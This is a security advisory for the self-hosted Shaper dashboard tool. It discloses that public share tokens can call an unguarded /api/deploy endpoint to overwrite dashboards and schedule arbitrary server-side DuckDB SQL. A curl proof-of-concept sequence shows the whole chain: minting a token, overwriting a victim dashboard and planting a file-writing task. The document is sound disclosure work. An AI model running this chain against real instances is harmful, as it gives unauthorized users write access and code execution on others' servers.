---
title: Missing authorization on /api/deploy lets share tokens run SQL
summary: Anyone with a public dashboard's share link can get a token that lets them rewrite every dashboard and plant scheduled SQL that runs on the server.
ghsa: GHSA-5mgr-r3cc-wcgf
repo: taleshape-com/shaper
severity: high
cwes: [CWE-862]
ecosystem: self-hosted
packages:
  - { name: '@taleshape/shaper', affected: '>= 0.21.0', patched: 0.25.2 }
  - { name: shaper-bin, affected: '>= 0.21.0', patched: 0.25.2 }
fixes:
  - https://github.com/taleshape-com/shaper/pull/427
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: jorinvo, role: coordinator }
  - { login: jorinvo, role: remediation_developer }
timeline:
  - { date: 2026-10-17, event: reported }
  - { date: 2026-10-19, event: patched }
  - { date: 2026-10-19, event: released, note: 0.25.2 }
  - { date: 2026-10-19, event: published }
links:
  - { label: 0.25.2 release notes, url: 'https://github.com/taleshape-com/shaper/releases/tag/v0.25.2' }
  - { label: '@taleshape/shaper on npm', url: 'https://www.npmjs.com/package/@taleshape/shaper' }
  - { label: shaper-bin on PyPI, url: 'https://pypi.org/project/shaper-bin/' }
---

## Summary

`POST /api/deploy` is the one state-changing endpoint that doesn't reject tokens scoped to a shared dashboard, so a read-only public-share ~~or embed token~~ can create, overwrite and delete any dashboard or task, and plant a task whose DuckDB SQL then runs server-side. Minting that token needs no password: `POST /api/auth/public` issues one for any public dashboard from its id alone, and that id is exactly what sits in the share link. Confirmed on v0.25.1 with default settings.

## Proof of concept

Acting only as someone who holds a public dashboard's share link, so all you have is its id:

```bash
# 1. get a viewer token for the dashboard - no password needed
curl -sX POST $B/api/auth/public -H 'Content-Type: application/json' -d '{"dashboardId":"<public-id>"}'      # -> {"jwt":"<PUB>"}

# 2. the dedicated write routes correctly reject that token
curl -sX POST $B/api/tasks  -H 'Content-Type: application/json'   -H "authorization: Bearer <PUB>" -d '{"name":"x","content":"SELECT 1","path":"/"}'   # 401
curl -sX POST $B/api/run/task -H 'Content-Type: application/json' -H "authorization: Bearer <PUB>" -d '{"content":"SELECT 1"}'                        # 401

# 3. /api/deploy doesn't, so the same token overwrites someone else's dashboard
curl -sX POST $B/api/deploy -H 'Content-Type: application/json' -H "authorization: Bearer <PUB>" \
  -d '{"apps":[{"operation":"update","type":"dashboard","data":{"id":"<victim-id>","content":"SELECT 1"}}]}'     # 200

# 4. and plants a task, whose content is this - arbitrary SQL plus a schedule tick so it runs:
#      COPY (SELECT 1) TO '/tmp/proof.csv';
#      SELECT CAST(INTERVAL '15 seconds' AS SCHEDULE) AS reload;
curl -sX POST $B/api/deploy -H 'Content-Type: application/json' -H "authorization: Bearer <PUB>" -d @task-deploy.json                                # 200
```

On v0.25.1 steps 3 and 4 return 200, the target dashboard's content is replaced, and when the scheduler fires the task it writes `/tmp/proof.csv` inside the container.

The cause is one missing line. Every other state-changing handler starts with `if _, hasId := claims["dashboardId"]; hasId { return 401 }` (CreateTask, RunTask, CreateDashboard, SaveDashboardVisibility and the rest), so a dashboard-scoped token can't reach them. `Deploy` leaves it out; its only gate is `if app.NoEdit && actor.Type == core.ActorUser`, which never matches a public actor and is off by default. `RequirePermission(Deploy)` doesn't catch it either, because `Actor.HasPermission` returns true for any actor that isn't an API key.

## Impact

A dashboard shared as public link (or password-protected link) hands anyone that can view the dashboard full create/update/delete over every dashboard and task. A task's content is arbitrary DuckDB SQL run server-side (only `PRAGMA` is blocked; `ATTACH`, `CREATE SECRET` and `COPY` are allowed and external access is on by default), so it reaches local file read and write, attaching other databases, and outbound requests via autoinstalled `httpfs`.

If `no-tasks` is set, only dashboards are affected.

## Affected scenarios

Any Shaper instance with version >= `0.21.0` and <= `0.25.1` that:

- shares a dashboard publicly or passport-protected
  - if you have `no-public-sharing` and `no-password-protected-sharing` set you cannot be affected
- and doesn't set `no-edit` (no edit disables deploys with a user jwt, only allows deploy with API key)
